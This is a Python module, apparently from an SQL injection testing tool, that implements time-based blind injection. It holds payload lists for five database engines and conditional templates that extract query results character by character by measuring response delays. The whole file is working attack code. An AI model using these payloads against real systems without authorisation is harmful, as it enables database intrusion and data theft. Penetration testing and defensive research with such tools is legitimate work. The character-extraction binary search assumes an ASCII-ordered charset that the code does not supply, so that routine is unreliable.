"""Time-based blind SQL injection technique."""

from typing import Dict, List, Optional, Generator
import time
from .base import BaseTechnique, TechniqueResult
from ..core.injector import InjectionPoint


class TimeBlind(BaseTechnique):
    """Time-based blind SQL injection detection and exploitation."""

    name = "Time-based blind"
    risk_level = 1

    # Default delay in seconds
    DEFAULT_DELAY = 5

    # Time-based payloads by DBMS
    PAYLOADS = {
        'mysql': [
            "' AND SLEEP({delay})-- -",
            '" AND SLEEP({delay})-- -',
            " AND SLEEP({delay})-- -",
            "') AND SLEEP({delay})-- -",
            "')) AND SLEEP({delay})-- -",
            "' OR SLEEP({delay})-- -",
            "' AND (SELECT SLEEP({delay}))-- -",
            "' AND BENCHMARK(10000000,SHA1('test'))-- -",
            "';SELECT SLEEP({delay})-- -",
        ],
        'postgresql': [
            "'; SELECT pg_sleep({delay})-- -",
            "' AND (SELECT pg_sleep({delay}))-- -",
            "' AND pg_sleep({delay})-- -",
            "'||pg_sleep({delay})-- -",
            "'; SELECT pg_sleep({delay});-- -",
            "' AND (SELECT CASE WHEN (1=1) THEN pg_sleep({delay}) ELSE pg_sleep(0) END)-- -",
        ],
        'mssql': [
            "'; WAITFOR DELAY '0:0:{delay}'-- -",
            "' WAITFOR DELAY '0:0:{delay}'-- -",
            "'); WAITFOR DELAY '0:0:{delay}'-- -",
            "' AND 1=1; WAITFOR DELAY '0:0:{delay}'-- -",
        ],
        'oracle': [
            "' AND DBMS_PIPE.RECEIVE_MESSAGE('x',{delay})='x'-- -",
            "' AND DBMS_LOCK.SLEEP({delay})=0-- -",
            "' || DBMS_PIPE.RECEIVE_MESSAGE('x',{delay})-- -",
        ],
        'sqlite': [
            # SQLite doesn't have native sleep, use heavy operations
            "' AND (SELECT COUNT(*) FROM sqlite_master,sqlite_master,sqlite_master)>0-- -",
            "' AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(100000000/2))))-- -",
        ],
    }

    # Conditional time payloads for data extraction
    CONDITIONAL_PAYLOADS = {
        'mysql': "' AND IF({condition},SLEEP({delay}),0)-- -",
        'postgresql': "' AND (SELECT CASE WHEN ({condition}) THEN pg_sleep({delay}) ELSE pg_sleep(0) END)-- -",
        'mssql': "' IF ({condition}) WAITFOR DELAY '0:0:{delay}'-- -",
        'oracle': "' AND CASE WHEN ({condition}) THEN DBMS_PIPE.RECEIVE_MESSAGE('x',{delay}) ELSE 'x' END='x'-- -",
    }

    def __init__(self, *args, delay: int = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.delay = delay or self.DEFAULT_DELAY
        self.detected_dbms = None

    def get_payloads(self) -> Generator[str, None, None]:
        """Generate time-based payloads."""
        # If target DBMS is specified, use those payloads first
        if self.target_dbms and self.target_dbms in self.PAYLOADS:
            for payload in self.PAYLOADS[self.target_dbms]:
                yield payload.format(delay=self.delay)

        # Then try all other DBMS payloads
        for dbms, payloads in self.PAYLOADS.items():
            if dbms != self.target_dbms:
                for payload in payloads:
                    yield payload.format(delay=self.delay)

    def test(self, point: InjectionPoint) -> Optional[TechniqueResult]:
        """Test for time-based blind injection."""
        for dbms, payloads in self.PAYLOADS.items():
            if self.target_dbms and self.target_dbms != dbms:
                continue

            for payload_template in payloads:
                payload = payload_template.format(delay=self.delay)
                result = self._test_payload(point, payload, dbms)
                if result and result.vulnerable:
                    self.detected_dbms = dbms
                    return result

        return None

    def _test_payload(self, point: InjectionPoint, payload: str,
                      dbms: str) -> Optional[TechniqueResult]:
        """Test a single time-based payload."""
        # Make request with delay payload
        resp, response_time = self.make_request(point, payload)

        # Analyze timing
        analysis = self.response_analyzer.analyze_time_response(
            response_time, self.delay, self.baseline_time
        )

        if analysis['vulnerable']:
            # Confirm with second request
            resp2, response_time2 = self.make_request(point, payload)
            analysis2 = self.response_analyzer.analyze_time_response(
                response_time2, self.delay, self.baseline_time
            )

            if analysis2['vulnerable']:
                return TechniqueResult(
                    vulnerable=True,
                    payload=payload,
                    confidence=0.85,
                    dbms=dbms,
                    details={
                        'delay': self.delay,
                        'response_time': response_time,
                        'baseline_time': self.baseline_time,
                        'confirmed': True,
                    }
                )

        return None

    def extract_data(self, point: InjectionPoint, query: str,
                     charset: str = None, dbms: str = None) -> Optional[str]:
        """Extract data character by character using time-based blind."""
        dbms = dbms or self.detected_dbms or self.target_dbms or 'mysql'

        if charset is None:
            charset = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_-@."

        result = ""
        position = 1
        max_length = 256

        while position <= max_length:
            found_char = False

            # Binary search for character
            char = self._binary_search_char(point, query, position, charset, dbms)

            if char:
                result += char
                found_char = True
                position += 1
            else:
                break

        return result if result else None

    def _binary_search_char(self, point: InjectionPoint, query: str,
                            position: int, charset: str, dbms: str) -> Optional[str]:
        """Binary search for character at position using timing."""
        low, high = 0, len(charset) - 1

        while low <= high:
            mid = (low + high) // 2
            char = charset[mid]

            # Test if char at position > mid
            condition = f"ASCII(SUBSTRING(({query}),{position},1))>{ord(char)}"
            is_greater = self._test_condition(point, condition, dbms)

            if is_greater is None:
                return None

            if is_greater:
                low = mid + 1
            else:
                # Test if equal
                condition = f"ASCII(SUBSTRING(({query}),{position},1))={ord(char)}"
                is_equal = self._test_condition(point, condition, dbms)

                if is_equal:
                    return char
                high = mid - 1

        return None

    def _test_condition(self, point: InjectionPoint, condition: str,
                        dbms: str) -> Optional[bool]:
        """Test a boolean condition using time delay."""
        template = self.CONDITIONAL_PAYLOADS.get(dbms)
        if not template:
            return None

        payload = template.format(condition=condition, delay=self.delay)
        resp, response_time = self.make_request(point, payload)

        if resp is None:
            return None

        # If response time >= delay, condition is true
        threshold = self.delay * 0.8
        return response_time >= threshold

    def get_length(self, point: InjectionPoint, query: str,
                   dbms: str = None) -> Optional[int]:
        """Get length of query result using binary search."""
        dbms = dbms or self.detected_dbms or self.target_dbms or 'mysql'

        low, high = 1, 256

        while low <= high:
            mid = (low + high) // 2

            condition = f"LENGTH(({query}))>{mid}"
            is_greater = self._test_condition(point, condition, dbms)

            if is_greater is None:
                return None

            if is_greater:
                low = mid + 1
            else:
                condition = f"LENGTH(({query}))={mid}"
                is_equal = self._test_condition(point, condition, dbms)

                if is_equal:
                    return mid
                high = mid - 1

        return None

    def check_condition(self, point: InjectionPoint, condition: str,
                        dbms: str = None) -> Optional[bool]:
        """Check if a SQL condition is true using time delay."""
        dbms = dbms or self.detected_dbms or self.target_dbms or 'mysql'
        return self._test_condition(point, condition, dbms)
